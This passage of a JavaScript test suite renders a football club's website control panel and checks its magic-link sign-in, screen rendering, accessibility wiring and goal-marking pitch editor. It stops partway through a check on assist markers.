/* ==========================================================================
   WHAT THE PANEL ACTUALLY DRAWS

   Every check in here renders the shipped panel - real markup, real shell,
   real lazy chunks, real modules - into src/test/dom.mjs and then asks a
   question about the result. Nothing is stubbed but the network.

   This exists because the panel's three worst bugs were all the same shape:
   a correct mechanism wired to almost nothing, with a check beside it
   asserting the mechanism existed. Static analysis cannot tell those apart.
   Rendering can.

   Every check below has a mutation probe at the bottom of the file proving it
   goes red when the thing it guards is broken.
   ========================================================================== */

import fs from 'node:fs';
import path from 'node:path';
import * as PR from './panel-runtime.mjs';
import { Element } from './dom.mjs';

const ROOT = PR.ROOT;

function fixtureRows() {
  const raw = JSON.parse(fs.readFileSync(path.join(ROOT, 'src/data/recovered-live.json'), 'utf8'));
  const rows = {};
  for (const [k, v] of Object.entries(raw)) {
    rows[k] = Array.isArray(v) ? v : Object.entries(v || {}).map(([key, data]) => ({ key, data }));
  }
  return rows;
}


/* Every authored selector in a stylesheet, split on commas, with the ones the
   test DOM's engine cannot parse counted rather than silently dropped. Also
   returns the bare class names, which is the weaker question kept as a
   fallback for exactly those unparseable selectors. */
export function cssSelectors(css) {
  const names = new Set([...css.matchAll(/\.(-?[_a-zA-Z][\w-]*)/g)].map((m) => m[1]));
  const bodies = css.replace(/\/\*[\s\S]*?\*\//g, '');
  const raw = [];
  for (const m of bodies.matchAll(/(^|[}{;])\s*([^{}@;]+)\{/g)) {
    for (const part of m[2].split(',')) {
      const sel = part.trim();
      /* A pseudo-element or state selector describes a rendering this DOM has
         no concept of; the base selector before it is what matters here. */
      const base = sel.replace(/::?[a-z-]+(\([^)]*\))?/g, '').trim();
      if (base && !/[>~+]/.test(base)) raw.push(base);
      else if (base) raw.push(base);
    }
  }
  /* A SELECTOR THAT NAMES NO CLASS OR ID IS NOT STYLING, IT IS THE RESET.
     `*{box-sizing:border-box;margin:0;padding:0}` matches every element on
     the page, so "is this element reached by some rule" is true of
     everything and the check passes whatever it is shown. It did: a probe
     that put `cp-chip` back - the class this check exists because of - went
     straight through. Excluding type-only selectors is what makes the
     question mean "styled deliberately" rather than "exists". */
  const selectors = []; let skipped = 0;
  const probe = new Element('div', null);
  for (const sel of [...new Set(raw)]) {
    if (!/[.#]/.test(sel)) continue;
    try { probe.matches(sel); selectors.push(sel); } catch { skipped += 1; }
  }
  return { selectors, names, skipped };
}

/* The panel a person actually opens: nav click, not a direct render call. */
async function everyPanel(ctx, keys, fn) {
  for (const k of keys) fn(k, await PR.openPanel(ctx, k));
}

/* A probe that silently changes nothing reports the check as weak when the
   check is fine. `bust` refuses to be a no-op.

   It takes a REGULAR EXPRESSION as well as a string, because the target here
   is minified and the minifier renames as the source moves: extracting the
   record checks into their own file renamed one binding and a probe aimed at
   `p.onSheet=h.starters...` stopped matching. It threw, exactly as designed -
   but a pattern that survives a rename is better than one that has to be
   re-aimed every time an unrelated function moves. */
function bust(src, find, replace) {
  const found = find instanceof RegExp ? find.test(src) : src.includes(find);
  if (!found) {
    throw new Error('mutation probe found nothing to break: ' + String(find)
      + ' is not in the shipped file. The probe must be re-aimed, not deleted.');
  }
  return find instanceof RegExp
    ? src.replace(new RegExp(find.source, find.flags.includes('g') ? find.flags : find.flags + 'g'), replace)
    : src.split(find).join(replace);
}

export async function panelChecks() {
  const out = [];
  const check = (name, cond, detail) => out.push({ name, cond: !!cond, detail });

  const rows = fixtureRows();
  const html = fs.readFileSync(path.join(ROOT, 'control.html'), 'utf8');
  const keys = PR.panelKeys(html);

  /* Twenty-two since Website stats. The count is asserted rather than derived
     so that a screen vanishing from the nav is a failure and not a quietly
     smaller loop. */
  check('the panel ships the twenty-two screens the nav offers', keys.length === 22,
    `control.html declares ${keys.length}`);

  /* ---------------------------------------------------------------------
     0. GETTING IN AT ALL.

     The panel signed in one way - email and password - with no reset link
     and no second route, so a forgotten password locked the club out of its
     own website and the only way back was the Supabase dashboard, which is a
     different login again. It happened. A link in an email is the way in
     now, and the password is the spare key behind a quiet button.

     RENDERED, NOT GREPPED, because this is the panel's recurring fault with
     the pieces rearranged: a sign-in screen that draws a button nothing is
     listening to is a screen that looks completely fine. */
  {
    const sent = [];
    const ctx0 = PR.boot({
      rows,
      fetch: (u, o) => {
        sent.push({ url: String(u), body: o && o.body });
        if (String(u).indexOf('/auth/v1/user') > -1) {
          return Promise.resolve({ ok: true, status: 200,
            json: () => Promise.resolve({ id: 'u-1', email: 'club@example.com' }) });
        }
        return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({}) });
      },
    });
    const d0 = ctx0.doc;
    const linkBtn = d0.querySelector('#cp-link-btn');
    const passField = d0.querySelector('#cp-pass-field');
    const toggle = d0.querySelector('#cp-use-pass');
    check('the sign-in screen leads with the link, not the password',
      !!linkBtn && !!passField && passField.hidden === true && !!toggle,
      linkBtn ? `password field hidden: ${passField && passField.hidden}` : 'no link button');
    /* THE SPARE KEY HAS TO BE REACHABLE. A sign-in that depends on email
       delivery and nothing else is one mail queue away from a club that
       cannot publish a result. */
    if (toggle) {
      PR.click(toggle);
      await PR.settle(ctx0);
      check('and the password is one press away when the email will not come',
        passField.hidden === false && d0.querySelector('#cp-login-btn').hidden === false
          && linkBtn.hidden === true,
        `pass ${passField.hidden}, signin ${d0.querySelector('#cp-login-btn').hidden}`);
    }

    /* `create_user: false` IS THE WHOLE SECURITY OF THE LINK. Without it an
       OTP request for any address at all creates the account it then emails,
       so a stranger past the club word could mint themselves a Supabase
       user. They still could not write anything, but an account nobody asked
       for is not a thing to hand out. */
    await ctx0.win.CP.sendLink('somebody@example.com', 'https://www.suesangelsfc.co.uk/control.html');
    const otp = sent.filter((r) => r.url.indexOf('/auth/v1/otp') > -1)[0];
    let body = {};
    try { body = JSON.parse((otp || {}).body || '{}'); } catch (e) { body = {}; }
    check('asking for a link never creates the account it emails',
      !!otp && body.create_user === false && body.email === 'somebody@example.com',
      otp ? otp.body : 'nothing was sent');
    check('and the link is told to come back to the panel',
      !!otp && otp.url.indexOf('redirect_to=') > -1
        && decodeURIComponent(otp.url.split('redirect_to=')[1]).indexOf('/control.html') > -1,
      otp ? otp.url : 'nothing was sent');

    /* THE WAY BACK IN. GoTrue returns the session in the URL's own fragment,
       which is also where this panel keeps its routing. */
    ctx0.win.location.hash = '#access_token=A1&refresh_token=R1&expires_in=3600&type=magiclink';
    const got = await ctx0.win.CP.fromLink();
    check('a link from the email signs the club in',
      !!got && got.access_token === 'A1' && !!got.user && got.user.email === 'club@example.com',
      JSON.stringify(got && { t: got.access_token, u: got.user && got.user.email }));
    /* The half that is not about auth at all: the shell routes on the
       fragment, so a session left in it opens a panel called
       `access_token=A1&...`, which is a screen that cannot exist. */
    check('and the tokens are taken out of the address bar before anything routes on them',
      ctx0.historyCalls.length > 0 && String(ctx0.win.location.hash).indexOf('access_token') < 0,
      `${ctx0.historyCalls.length} calls, hash now ${JSON.stringify(ctx0.win.location.hash)}`);
    check('the session is kept so a reload does not ask again',
      /R1/.test(ctx0.win.localStorage.getItem('sa-cp-session') || ''),
      ctx0.win.localStorage.getItem('sa-cp-session'));
  }

  /* THE NEGATIVE, and it is the one that matters: every screen in the panel
     reads `state.user`, so a session with nobody in it would enter the app
     with no idea who is signed in. A token the server will not vouch for is
     no session at all. */
  {
    const ctx0b = PR.boot({
      rows,
      fetch: (u) => (String(u).indexOf('/auth/v1/user') > -1
        ? Promise.resolve({ ok: false, status: 401, json: () => Promise.resolve({}) })
        : Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({}) })),
    });
    ctx0b.win.location.hash = '#access_token=A1&refresh_token=R1&expires_in=3600';
    const bad = await ctx0b.win.CP.fromLink();
    check('a token the server will not vouch for signs nobody in',
      bad === null && !ctx0b.win.localStorage.getItem('sa-cp-session'),
      JSON.stringify(bad));
  }

  /* ---------------------------------------------------------------------
     1. EVERY SCREEN RENDERS. Eighteen of the twenty-one live in lazy chunks
     that are fetched through the shell's own need()/load() path, so this
     also proves CHUNK_OF maps every panel to a chunk that exists, registers
     the module it promises, and does it through the hashed URL the build
     stamped into CP_CHUNKS. Nothing here supplies those URLs. */
  const ctx = PR.boot({ rows });
  const drew = {};
  const errored = [];
  await everyPanel(ctx, keys, (k, r) => {
    drew[k] = r.html.length;
    const t = r.body && r.body.querySelector('.state__title');
    if (t && /Could not load|Not built yet/i.test(t.textContent)) errored.push(k);
  });
  check('every screen renders rather than reporting a failure',
    errored.length === 0, errored.join(', '));
  const blank = keys.filter((k) => !drew[k]);
  check('every screen draws something', blank.length === 0, blank.join(', '));

  const lazyLoaded = ctx.loaded.filter((f) => /^control-/.test(f) && f !== 'control-seed.js');
  check('opening the screens fetches the lazy chunks, and only through the shell',
    lazyLoaded.length >= 12, `${lazyLoaded.length} chunks fetched`);

  /* ---------------------------------------------------------------------
     2. NAVIGATION. One panel visible, one nav item active, and the heading
     is the nav LABEL - not the button, which also holds a count badge that
     setCount hides rather than removes. That is how the Fixtures screen came
     to be titled "Fixtures 0". */
  const titleWrong = [];
  await everyPanel(ctx, keys, (k) => {
    const lab = ctx.doc.querySelector('[data-module="' + k + '"] .cp-nav__label');
    const title = ctx.doc.querySelector('[data-cp-title]');
    if (lab && title && title.textContent.trim() !== lab.textContent.trim()) {
      titleWrong.push(`${k}: "${title.textContent}"`);
    }
  });
  check('a screen is headed by its own name, with no stray count digit',
    titleWrong.length === 0, titleWrong.join(' | '));
  check('exactly one screen is visible at a time',
    ctx.doc.querySelectorAll('.cp-panel').filter((p) => !p.hidden).length === 1);
  check('exactly one nav item is marked active',
    ctx.doc.querySelectorAll('.cp-nav__item.is-active').length === 1);
  check('the screen is not left marked busy once it has drawn',
    keys.every((k) => !ctx.doc.querySelector('#panel-' + k).getAttribute('aria-busy')));

  /* ---------------------------------------------------------------------
     3. THE HINT UNDER A FIELD REACHES A SCREEN READER. Counted on the
     rendered output, not on the existence of wireHints. */
  let hints = 0; let wired = 0; let misdescribed = 0;
  let orphanLabels = 0; let dupIds = 0;
  const badWhere = [];
  await everyPanel(ctx, keys, (k, r) => {
    const b = r.body; if (!b) return;
    for (const el of b.querySelectorAll('input,select,textarea')) {
      const scope = el.closest('label') || el;
      const next = scope.nextElementSibling;
      const own = next && next.classList
        && (next.classList.contains('field__hint') || next.classList.contains('cp-note'))
        ? next : null;
      if (own) { hints += 1; if (own.id && el.getAttribute('aria-describedby') === own.id) wired += 1; }
      /* THE NEGATIVE CHECK, which is the one that matters. A field described
         by a sentence belonging to a different field is a wrong answer read
         with total confidence - worse than the silence it replaced. */
      if (el.getAttribute('aria-describedby') && !own) misdescribed += 1;
    }
    for (const l of b.querySelectorAll('label')) {
      const f = l.getAttribute('for');
      if (f && !ctx.doc.querySelector('#' + f)) orphanLabels += 1;
    }
    const seen = new Set();
    for (const e of b.querySelectorAll('[id]')) {
      const i = e.getAttribute('id');
      if (seen.has(i)) dupIds += 1;
      seen.add(i);
    }
    for (const a of b.querySelectorAll('.cp-where a')) {
      const h = a.getAttribute('href') || '';
      if (h.startsWith('/') && !fs.existsSync(path.join(ROOT, h.replace(/^\//, '').split('#')[0]))) {
        badWhere.push(k + ' -> ' + h);
      }
    }
  });
  check('every hint written beside a field is announced with that field',
    hints > 0 && wired === hints, `${wired} of ${hints} wired`);
  check('no field is described by a sentence belonging to another field',
    misdescribed === 0, `${misdescribed} misdescribed`);
  check('no label in the panel points at a control that is not there',
    orphanLabels === 0, `${orphanLabels} orphan labels`);
  check('no screen renders the same id twice', dupIds === 0, `${dupIds} duplicates`);
  check('every "shows on the website" link points at a page that exists',
    badWhere.length === 0, badWhere.slice(0, 5).join(' | '));

  /* ---------------------------------------------------------------------
     3b. EVERY CONTROL HAS A NAME, AND EVERY ARIA REFERENCE LANDS.

     These are the rules an automated audit would apply, computed on the
     rendered DOM rather than sampled by hand once. The panel passes all of
     them today; the point of writing them down is that it goes on passing
     when somebody adds the twenty-second screen. `aria-describedby` pointing
     at an id that is not in the document is the specific failure worth
     naming: it reads to a screen reader as no description at all, which is
     indistinguishable from never having written one. */
  const a11y = { unnamed: [], anon: [], dangling: [], noScope: 0, posTab: 0, noAlt: [] };
  const accessibleName = (el) => {
    if ((el.getAttribute('aria-label') || '').trim()) return true;
    const lb = el.getAttribute('aria-labelledby');
    if (lb && lb.split(/\s+/).some((id) => id && ctx.doc.querySelector('#' + id))) return true;
    if ((el.getAttribute('title') || '').trim()) return true;
    const id = el.getAttribute('id');
    if (id && ctx.doc.querySelector('label[for="' + id + '"]')) return true;
    const wrap = el.closest('label');
    return !!(wrap && wrap.textContent.trim());
  };
  const scanA11y = (root, where) => {
    for (const el of root.querySelectorAll('input,select,textarea')) {
      if ((el.getAttribute('type') || '').toLowerCase() === 'hidden') continue;
      if (!accessibleName(el)) a11y.unnamed.push(where + ' ' + el.localName + '#' + (el.getAttribute('id') || ''));
    }
    for (const el of root.querySelectorAll('button,a')) {
      if (el.textContent.trim() || accessibleName(el)) continue;
      a11y.anon.push(where + ' <' + el.localName + '> ' + el.outerHTML.slice(0, 70));
    }
    for (const el of root.querySelectorAll('[aria-describedby],[aria-labelledby],[aria-controls],[aria-owns]')) {
      for (const a of ['aria-describedby', 'aria-labelledby', 'aria-controls', 'aria-owns']) {
        const v = el.getAttribute(a);
        if (!v) continue;
        for (const id of v.split(/\s+/)) {
          if (id && !ctx.doc.querySelector('#' + id)) a11y.dangling.push(where + ' ' + a + '="' + id + '"');
        }
      }
    }
    for (const th of root.querySelectorAll('th')) if (!th.getAttribute('scope')) a11y.noScope += 1;
    for (const el of root.querySelectorAll('[tabindex]')) if (+el.getAttribute('tabindex') > 0) a11y.posTab += 1;
    for (const im of root.querySelectorAll('img')) if (im.getAttribute('alt') === null) a11y.noAlt.push(where);
  };
  await everyPanel(ctx, keys, (k, r) => { if (r.body) scanA11y(r.body, k); });

  /* ---------------------------------------------------------------------
     4. A SCREEN WITH NO DATA STILL DRAWS. The club's own publish runs the
     generator, so a screen that throws on an empty table takes the deploy
     with it. Every screen is rendered against seven empty tables. */
  const bare = PR.boot({ rows, empty: true });
  const bareFail = [];
  const bareBlank = [];
  for (const k of keys) {
    try {
      const r = await PR.openPanel(bare, k);
      const t = r.body && r.body.querySelector('.state__title');
      if (t && /Could not load/i.test(t.textContent)) {
        bareFail.push(k + ': ' + (r.body.querySelector('.state__body') || {}).textContent);
      }
      if (!r.html.length) bareBlank.push(k);
    } catch (e) { bareFail.push(k + ': ' + e.message); }
  }
  check('every screen survives a database with nothing in it',
    bareFail.length === 0, bareFail.slice(0, 3).join(' | '));
  check('a screen with no data says so rather than going blank',
    bareBlank.length === 0, bareBlank.join(', '));

  /* ---------------------------------------------------------------------
     5. WHO A MATCH CAN NAME. The team sheet is the gate for everything
     claimed about the match, and the failure was never in offer() - it was
     that eight of the nine dropdowns were built as strings before the dialog
     existed, so the date filter found no date field and waved everybody
     through. Counted here on the rendered dialog. */
  const res = await PR.openPanel(ctx, 'results');

  /* A MATCH THE WEBSITE PUBLISHES THAT THE PANEL DOES NOT KNOW EXISTS.
     src/data/match-additions.json carries a result only an admin session can
     write - a walkover, where nothing has to be found out afterwards - so the
     points reach every published figure at once. Until it is a real row the
     club cannot put a team sheet or a report on it, which is the same bind the
     News screen's article import answers. Rendered rather than grepped,
     because this panel's recurring fault is a correct mechanism attached to
     nothing. */
  {
    const seedAdds = (ctx.win.SA_SEED || {}).matchAdditions || [];
    const banner = res.body.querySelectorAll('[data-import-matches]');
    if (seedAdds.length) {
      check('the Results screen offers a match the site publishes and the database lacks',
        banner.length === 1 && /not in the database yet/.test(res.html)
          && seedAdds.every((m) => res.html.includes(m.home) && res.html.includes(m.date)),
        `${banner.length} buttons, ${seedAdds.length} offered`);
      /* THE GUARD, RENDERED. An offer to import a match the club has already
         recorded is worse than no offer: pressing it would overwrite the team
         sheet and the report with the file's bare record. */
      const owned = PR.boot({
        rows: {
          ...rows,
          matches: [...rows.matches, ...seedAdds.map((m) => ({
            key: m.id, updated_at: '2026-11-22T12:00:00Z', data: { ...m },
          }))],
        },
      });
      const r6 = await PR.openPanel(owned, 'results');
      check('and says nothing once the club has recorded it itself',
        r6.body.querySelectorAll('[data-import-matches]').length === 0
          && !/not in the database yet/.test(r6.html));
      /* AND UNDER ITS OWN KEY, which a result entered through Fixtures has:
         `f20261122-brockwell`, not the `r` key the file is written under. */
      const viaFixture = PR.boot({
        rows: {
          ...rows,
          matches: [...rows.matches, ...seedAdds.map((m) => ({
            key: String(m.id).replace(/^r/, 'f'), updated_at: '2026-11-22T12:00:00Z',
            data: { ...m, id: undefined },
          }))],
        },
      });
      const r7 = await PR.openPanel(viaFixture, 'results');
      check('matched on the day and the two clubs, not on the key the file used',
        r7.body.querySelectorAll('[data-import-matches]').length === 0,
        r7.html.slice(0, 0) || 'offered again under a different key');
    } else {
      check('the Results screen offers nothing to import when there is nothing to import',
        banner.length === 0);
    }
  }

  let sheetSize = 0; let modal = null; let chosen = null;
  for (const tr of res.body.querySelectorAll('tr[data-key]')) {
    const k = tr.getAttribute('data-key');
    const m = rows.matches.find((x) => x.key === k);
    /* NOT SIMPLY THE NEWEST MATCH WITH A TEAM SHEET. The dialog opened here
       is asked three different questions below, and each needs the record to
       hold the thing it is about: the claim pickers only exist where there
       are goals, and the shootout box is only shut where the tie was not
       decided on one. Taking the first full sheet meant whichever match the
       club saved last, and on 28 October that became a goalless cup tie
       settled on penalties - so the claims check saw three dropdowns instead
       of seven and the shootout check found the box correctly open and called
       it a failure. Both were checks conditioned on live data, and the data
       moved. */
    if (m && (m.data.starters || []).length >= 11
      && (m.data.goals || []).length > 0 && (m.data.kind || 'score') === 'score') {
      chosen = m;
      sheetSize = new Set([...(m.data.starters || []), ...(m.data.bench || [])]
        .map((x) => String(x.num))).size;
      PR.click(tr.querySelector('[data-edit]'));
      await PR.settle(ctx);
      PR.flushMutations(ctx.doc.body);
      await PR.settle(ctx);
      modal = ctx.doc.querySelector('.modal-backdrop');
      break;
    }
  }
  check('a match with a full team sheet, goals and an ordinary score can be opened for editing',
    !!modal && sheetSize >= 11 && (chosen.data.goals || []).length > 0,
    `sheet ${sheetSize}, ${chosen ? (chosen.data.goals || []).length : 0} goals`);

  if (modal) {
    /* The own-goal choice on a scorer dropdown is not a player and is not a
       claim about anybody on the sheet, so it is not counted against the
       ring. Everything else with a value is a person. */
    const opts = (s) => s.querySelectorAll('option')
      .filter((o) => o.getAttribute('value') && o.getAttribute('value') !== 'og').length;
    const claims = [
      ...['m-capt', 'm-motm', 'm-keeper'].map((id) => [id, modal.querySelector('#' + id)]),
      ...modal.querySelectorAll('[data-g-num]').map((s, i) => ['scorer ' + i, s]),
      ...modal.querySelectorAll('[data-g-anum]').map((s, i) => ['assist ' + i, s]),
    ].filter(([, s]) => s);
    const wide = claims.filter(([, s]) => opts(s) > sheetSize).map(([n, s]) => `${n}=${opts(s)}`);
    check('every claim about a match can only name somebody on its team sheet',
      claims.length >= 7 && wide.length === 0,
      `sheet ${sheetSize}; too wide: ${wide.join(', ')}`);

    /* HOW THE SIDE PLAYED, rendered rather than grepped for. This is the
       panel's recurring fault in one sentence - a correct mechanism attached
       to nothing - so the question is whether the three selects are actually
       on the dialog with the options the site can publish, and whether a
       value already stored comes back selected rather than silently reset.
       The list is built from VOCAB, so what can be entered and what can be
       published cannot drift apart. */
    {
      const axes = ['press', 'build', 'attack']
        .map((k) => [k, modal.querySelector(`[data-ap="${k}"]`)]);
      check('the match editor asks how the side played, on three axes',
        axes.every(([, el]) => el),
        axes.filter(([, el]) => !el).map(([k]) => k).join(' ') || 'all three');
      const press = axes[0][1];
      check('and each offers a blank, because nothing is guessed from the team sheet',
        !!press && press.querySelectorAll('option')
          .filter((o) => o.getAttribute('value') === '').length === 1);
      check('and the options are the ones the site can publish',
        !!press && press.querySelectorAll('option').map((o) => o.getAttribute('value'))
          .filter(Boolean).join(' ') === 'high mid low',
        press ? press.querySelectorAll('option').map((o) => o.getAttribute('value')).join('|') : '-');
      /* A value already stored has to come back selected. The same trap as
         the position alias: a select that cannot find its own value falls
         back to its first option, and the next save rewrites an answer
         nobody touched. */
      const ctx2 = PR.boot({
        rows: {
          ...rows,
          matches: rows.matches.map((m) => (m.key === chosen.key
            ? { ...m, data: { ...m.data, approach: { press: 'low', build: 'direct' } } } : m)),
        },
      });
      const r2 = await PR.openPanel(ctx2, 'results');
      const tr2 = r2.body.querySelectorAll('tr[data-key]')
        .filter((t) => t.getAttribute('data-key') === chosen.key)[0];
      if (tr2) {
        PR.click(tr2.querySelector('[data-edit]'));
        await PR.settle(ctx2);
        PR.flushMutations(ctx2.doc.body);
        await PR.settle(ctx2);
        const m2 = ctx2.doc.querySelector('.modal-backdrop');
        const chosenOf = (k) => {
          const el = m2 && m2.querySelector(`[data-ap="${k}"]`);
          const sel = el && el.querySelectorAll('option')
            .filter((o) => o.getAttribute('selected') != null || o.selected)
            .map((o) => o.getAttribute('value'));
          return (sel || []).join('');
        };
        check('an approach already recorded comes back selected, never reset',
          chosenOf('press') === 'low' && chosenOf('build') === 'direct' && chosenOf('attack') === '',
          `${chosenOf('press')}/${chosenOf('build')}/${chosenOf('attack')}`);
      }
    }

    /* MARKING A GOAL ON THE PITCH, RENDERED AND DRIVEN.
       The club records what a goal was struck with and roughly where from -
       three buckets - and asked for the Harry Kane picture: every goal as a
       point on a pitch. The point is the record now, so the three-bucket
       dropdown has to stop being editable the moment there is one, or the
       two say different things about one goal the first time somebody moves
       the marker and leaves the select alone.

       Driven rather than grepped, for this panel's recurring reason: a
       correct mechanism attached to nothing passes every static check. The
       button is pressed, the chunk is fetched through the shell's own
       loader, the dialog is opened, the marker is moved with a key and the
       record is read back. */
    {
      const withSpot = {
        ...chosen,
        data: {
          ...chosen.data,
          /* `penalty` is cleared as well as `situation`, because the editor
             reads one from the other: a penalty is struck from the spot, so
             it is correctly offered no marker at all, and on 29 November the
             newest qualifying match arrived with a penalty as its first
             goal and this read as the button having disappeared. The same
             conditioned-on-live-data trap as the one noted at `chosen`, one
             field further in. */
          goals: (chosen.data.goals || []).map((g, i) => (i === 0
            ? { ...g, og: false, penalty: false, situation: '', spot: { x: 38.5, y: 9.2 } }
            : { ...g, og: false, penalty: false, situation: '', spot: undefined })),
        },
      };
      const ctx3 = PR.boot({
        rows: { ...rows, matches: rows.matches.map((m) => (m.key === chosen.key ? withSpot : m)) },
      });
      const r3 = await PR.openPanel(ctx3, 'results');
      const tr3 = r3.body.querySelectorAll('tr[data-key]')
        .filter((t) => t.getAttribute('data-key') === chosen.key)[0];
      PR.click(tr3.querySelector('[data-edit]'));
      await PR.settle(ctx3);
      PR.flushMutations(ctx3.doc.body);
      await PR.settle(ctx3);
      const m3 = ctx3.doc.querySelector('.modal-backdrop');
      const cards = m3 ? m3.querySelectorAll('[data-goal]') : [];
      const btn0 = cards[0] && cards[0].querySelector('[data-g-mark="g"]');
      check('a goal already marked on the pitch says so on its card',
        !!btn0 && btn0.getAttribute('class').includes('is-set'),
        btn0 ? btn0.getAttribute('class') : 'no button');
      /* THE HALF THAT MATTERS. A button that reads "Marked" on every card
         would pass the check above and tell the club nothing. */
      const btn1 = cards[1] && cards[1].querySelector('[data-g-mark="g"]');
      check('a goal nobody has marked does not claim to be',
        cards.length < 2 || (!!btn1 && !btn1.getAttribute('class').includes('is-set')),
        btn1 ? btn1.getAttribute('class') : `${cards.length} cards`);
      /* ONE FACT, ONE SOURCE. The zone dropdown is the same answer in three
         buckets, so while there is a point it cannot be edited. */
      const z0 = cards[0] && cards[0].querySelector('[data-g-zone]');
      const z1 = cards[1] && cards[1].querySelector('[data-g-zone]');
      check('the three-bucket zone is switched off where a point is marked',
        !!z0 && z0.getAttribute('disabled') != null
          && (cards.length < 2 || (!!z1 && z1.getAttribute('disabled') == null)),
        `${z0 && z0.getAttribute('disabled')} / ${z1 && z1.getAttribute('disabled')}`);

      /* The pitch itself, fetched on the press like the report writer. */
      if (btn1) {
        PR.click(btn1);
        await PR.settle(ctx3);
        await PR.settle(ctx3);
        const dlg = ctx3.doc.querySelector('.cpp');
        check('pressing Mark fetches the pitch chunk and opens it',
          !!dlg && !!dlg.querySelector('.cpp__svg'), dlg ? 'open' : 'nothing opened');
        if (dlg) {
          /* A POINTER IS NOT THE ONLY WAY TO ANSWER. The arrow keys are the
             only route a keyboard has into this control, and a picker a
             keyboard cannot reach is a field only a mouse can fill in. */
          /* WHICH END IS WHICH, WRITTEN ON THE PITCH. Every mark on this
             site is read with y=0 at the goal the event is about, so the club
             never tells us which way it kicked - and that convention lived in
             a sentence above the diagram, where a convention gets skimmed.
             Somebody reading it backwards puts every goal in his own
             six-yard box and the record looks perfectly fine.

             BOTH ENDS, AND OPPOSITE. One label would pass whichever way
             round it was, which is the failure being guarded against. */
          /* THE MARKER LOOKS LIKE WHAT IT IS, in the vocabulary the
             published maps use: a goal filled, an assist the same mark
             hollow, a save a cross. One orange pin for all three meant the
             screen where somebody DECIDES carried less than the page that
             publishes it. */
          check('a goal is marked with a filled disc',
            !!dlg.querySelector('.cpp__mark .cpp__pin')
              && !dlg.querySelector('.cpp__mark .cpp__x'),
            'filled');
          /* AND THE GOAL IS DRAWN. Every reading this dialog gives is a
             distance from it, and it was the one thing on a pitch about
             shooting that was not on the pitch. */
          check('the goal mouth is drawn at the end the reading measures from',
            !!dlg.querySelector('.cpp__goal'), 'drawn');
          const ends = Array.from(dlg.querySelectorAll('.cpp__end'))
            .map((t) => t.textContent.trim());
          check('the goal picker names both ends of the pitch, and they differ',
            ends.length === 2 && ends[0] !== ends[1] && ends.every(Boolean),
            JSON.stringify(ends));
          check('and the end at the top is the one the club was attacking',
            /attack/i.test(ends[0] || '') && /own/i.test(ends[1] || ''),
            JSON.stringify(ends));
          const field = dlg.querySelector('.cpp__svg');
          const ev = new PR.DomEvent('keydown', { bubbles: true });
          ev.key = 'ArrowUp';
          field.dispatchEvent(ev);
          await PR.settle(ctx3);
          /* Read off the screen, not off the record handed in: the editor
             carries its own copy of the goals (carryAssists rebuilds them),
             so a check reading the fixture would pass whether anything
             reached the form or not. One press up from the middle of the box
             is y 11, which is 15.4 in the pitch's own 140-tall box. */
          const mark = dlg.querySelector('[data-mark]');
          check('the arrow keys move the marker, so a keyboard can answer',
            !!mark && mark.getAttribute('hidden') == null
              && /15\.40/.test(mark.getAttribute('transform') || ''),
            mark ? `${mark.getAttribute('hidden')} ${mark.getAttribute('transform')}` : 'no marker');
          /* And the card behind it says so straight away, rather than at
             the end: a button still reading "Mark it" over a marked point
             is how somebody marks the same goal twice. */
          check('marking a point sets the card behind the dialog',
            btn1.getAttribute('class').includes('is-set')
              && cards[1].querySelector('[data-g-zone]').disabled === true,
            btn1.getAttribute('class'));
          /* AND IT REACHES THE RECORD, which for months it did not. The
             writer rebuilds each goal from an explicit list of fields and
             never named `spot`, so the picker set it, the card said "Marked
             on the pitch", and the save threw it away - every point the club
             ever marked, on a goal and on an assist alike. Everything above
             this line passed throughout, because every one of them is a
             question about the SCREEN. The club found it by marking a goal
             and opening the record again. */
          const done3 = dlg.querySelector('[data-cpp-close]');
          if (done3) { PR.click(done3); await PR.settle(ctx3); }
          const save3 = m3.querySelector('[data-save]');
          if (save3) {
            PR.click(save3);
            await PR.settle(ctx3);
            await PR.settle(ctx3);
            const w3 = ctx3.store.writes
              .filter((x) => x.op === 'upsert' && x.t === 'matches' && x.d);
            const saved = ((w3[0] || {}).d || {}).goals || [];
            /* The point just marked, on the goal it was marked on, and the
               one that was already stored still on the first - a writer that
               passed the stored record through untouched would keep that one
               and lose this one, which is exactly what it did. */
            check('a point marked on the pitch is written onto the goal',
              saved.length > 1 && saved[1] && saved[1].spot
                && saved[1].spot.y === 11 && saved[1].spot.x === 50,
              JSON.stringify(saved.map((g) => g && g.spot)));
            check('and a goal that was already marked keeps its own point',
              saved.length > 0 && saved[0] && saved[0].spot
                && saved[0].spot.x === 38.5 && saved[0].spot.y === 9.2,
              JSON.stringify(saved[0] && saved[0].spot));
          }
        }
      }
    }

    /* THE OTHER HALF OF THE PAIR, DRAWN.
       A goal and its assist are one event described twice, and the picker
       showed one at a time: marking where the pass was played from with no
       sight of where the shot was struck is placing half a relationship
       blind. So the companion is drawn dimmed with a hairline to the live
       marker.

       CRAFTED, because no goal in the archive carries both points - the
       fields are days old - and a check reading the shipped record would
       pass today with nothing implemented and go red on the day the club
       marks its first pair. Both halves are asked: a goal whose assist has
       no point must draw no companion, or a club that has answered once
       sees a mark it never made. */
    {
      const anum = ((chosen.data.starters || [])[1] || {}).num
        || ((chosen.data.goals || [])[0] || {}).num;
      const withPair = {
        ...chosen,
        data: {
          ...chosen.data,
          assists: [],
          goals: (chosen.data.goals || []).map((g, i) => (i === 0
            ? { ...g, og: false, situation: '', spot: { x: 70, y: 30 },
              assist: { num: anum, type: 'pass', spot: { x: 20, y: 40 } } }
            : { ...g, og: false, situation: '', spot: undefined,
              assist: { num: anum, type: 'pass' } })),
        },
      };
      const ctx5 = PR.boot({
        rows: { ...rows, matches: rows.matches.map((m) => (m.key === chosen.key ? withPair : m)) },
      });
      const r5 = await PR.openPanel(ctx5, 'results');
      const tr5 = r5.body.querySelectorAll('tr[data-key]')
        .filter((t) => t.getAttribute('data-key') === chosen.key)[0];
      PR.click(tr5.querySelector('[data-edit]'));
      await PR.settle(ctx5);
      PR.flushMutations(ctx5.doc.body);
      await PR.settle(ctx5);
      const m5 = ctx5.doc.querySelector('.modal-backdrop');
      const c5 = m5 ? m5.querySelectorAll('[data-goal]') : [];
      const aBtn = c5[0] && c5[0].querySelector('[data-g-mark="a"]');
      check('an assist that carries a point says so on its own card',
        !!aBtn && aBtn.getAttribute('class').includes('is-set'),
        aBtn ? aBtn.getAttribute('class') : 'no assist button');
      if (aBtn) {
        PR.click(aBtn);
